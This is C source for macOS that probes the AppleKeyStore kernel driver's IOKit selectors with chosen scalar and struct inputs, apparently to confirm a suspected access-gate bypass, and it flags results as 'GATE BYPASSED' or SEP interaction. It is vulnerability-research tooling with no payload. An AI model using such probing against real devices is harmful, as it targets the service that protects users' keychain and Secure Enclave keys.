/*
 * aks_gate_verify.c -- Verify sel 8/32 gate bypass with 1 scalar
 *
 * The extended probe found s[0]=1 with 1 scalar returns 0xe00002f0 (SEP).
 * The confused deputy probe used 2 scalars (wrong). This verifies the
 * exact bypass condition: 1 scalar input with various values.
 *
 * Compile: clang -o aks_gate_verify aks_gate_verify.c -framework IOKit -framework CoreFoundation -O2
 */

#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <sys/time.h>
#include <mach/mach.h>
#include <IOKit/IOKitLib.h>
#include <IOKit/IOReturn.h>
#include <CoreFoundation/CoreFoundation.h>

static const char *kr_name(kern_return_t kr) {
    switch (kr) {
        case kIOReturnSuccess: return "SUCCESS";
        case kIOReturnBadArgument: return "BadArg";
        case kIOReturnNotPermitted: return "NotPermitted";
        case kIOReturnNotPrivileged: return "NotPrivileged";
        default: return NULL;
    }
}

static void print_kr(kern_return_t kr) {
    const char *name = kr_name(kr);
    if (name) printf("%s", name);
    else printf("0x%08x", kr);
}

static uint64_t time_us(void) {
    struct timeval tv;
    gettimeofday(&tv, NULL);
    return (uint64_t)tv.tv_sec * 1000000 + tv.tv_usec;
}

int main(void) {
    setlinebuf(stdout);

    CFMutableDictionaryRef match = IOServiceMatching("AppleKeyStore");
    io_iterator_t iter;
    IOServiceGetMatchingServices(kIOMainPortDefault, match, &iter);
    io_service_t service = IOIteratorNext(iter);
    IOObjectRelease(iter);

    io_connect_t conn = 0;
    IOServiceOpen(service, mach_task_self(), 0, &conn);
    IOObjectRelease(service);
    if (!conn) { printf("Failed to open\n"); return 1; }

    printf("AppleKeyStore gate bypass verification (Neo A18 Pro)\n\n");

    uint32_t sels[] = {8, 32, 17, 31, 35};

    for (size_t si = 0; si < sizeof(sels)/sizeof(sels[0]); si++) {
        uint32_t sel = sels[si];
        printf("=== Selector %u ===\n", sel);
        printf("%-12s %-6s %-16s %8s\n", "Shape", "Value", "Result", "Time(us)");

        /* 0 scalars */
        uint64_t t0 = time_us();
        kern_return_t kr = IOConnectCallScalarMethod(conn, sel, NULL, 0, NULL, NULL);
        uint64_t t1 = time_us();
        printf("%-12s %-6s ", "scalar(0)", "n/a");
        print_kr(kr); printf("%*s%8llu\n", (int)(16 - (kr_name(kr) ? strlen(kr_name(kr)) : 10)), "", t1-t0);

        /* 1 scalar with various values */
        uint64_t vals[] = {0, 1, 2, 3, 4, 5, 10, 0xFF, 0xFFFF, 0xFFFFFFFF};
        for (size_t vi = 0; vi < sizeof(vals)/sizeof(vals[0]); vi++) {
            uint64_t s[1] = {vals[vi]};
            uint64_t total = 0;
            kern_return_t kr2 = 0;
            for (int r = 0; r < 5; r++) {
                t0 = time_us();
                kr2 = IOConnectCallScalarMethod(conn, sel, s, 1, NULL, NULL);
                t1 = time_us();
                total += (t1 - t0);
            }
            char label[16];
            snprintf(label, sizeof(label), "0x%llx", vals[vi]);
            printf("%-12s %-6s ", "scalar(1)", label);
            print_kr(kr2);
            int len = kr_name(kr2) ? (int)strlen(kr_name(kr2)) : 10;
            printf("%*s%8llu", 16 - len, "", total/5);
            if (kr2 != kr && kr == kIOReturnNotPermitted) printf("  ** GATE BYPASSED **");
            if (kr2 == (kern_return_t)0xe00002f0) printf("  [SEP INTERACTION]");
            if (kr2 == kIOReturnSuccess) printf("  ** SUCCESS **");
            printf("\n");
        }

        /* 1 scalar with value 1, try output capture */
        uint64_t s_out[16];
        uint32_t s_out_cnt = 16;
        uint64_t s_in[1] = {1};
        kr = IOConnectCallScalarMethod(conn, sel, s_in, 1, s_out, &s_out_cnt);
        printf("%-12s %-6s ", "1+out", "1");
        print_kr(kr);
        printf(" out_count=%u", s_out_cnt);
        if (kr == kIOReturnSuccess && s_out_cnt > 0) {
            for (uint32_t j = 0; j < s_out_cnt && j < 4; j++)
                printf(" [%u]=0x%llx", j, s_out[j]);
        }
        printf("\n");

        /* Struct input with 1 scalar */
        uint8_t sbuf[132];
        memset(sbuf, 0, sizeof(sbuf));
        size_t sout_sz = 4096;
        uint8_t sout_buf[4096];
        kr = IOConnectCallMethod(conn, sel, s_in, 1, sbuf, 132,
                                  NULL, NULL, sout_buf, &sout_sz);
        printf("%-12s %-6s ", "1+struct", "1+132B");
        print_kr(kr);
        printf(" struct_out=%zu", sout_sz);
        if (kr == kIOReturnSuccess && sout_sz > 0) {
            printf(" data:");
            for (size_t j = 0; j < 32 && j < sout_sz; j++)
                printf("%02x", sout_buf[j]);
        }
        printf("\n\n");
    }

    IOServiceClose(conn);
    return 0;
}
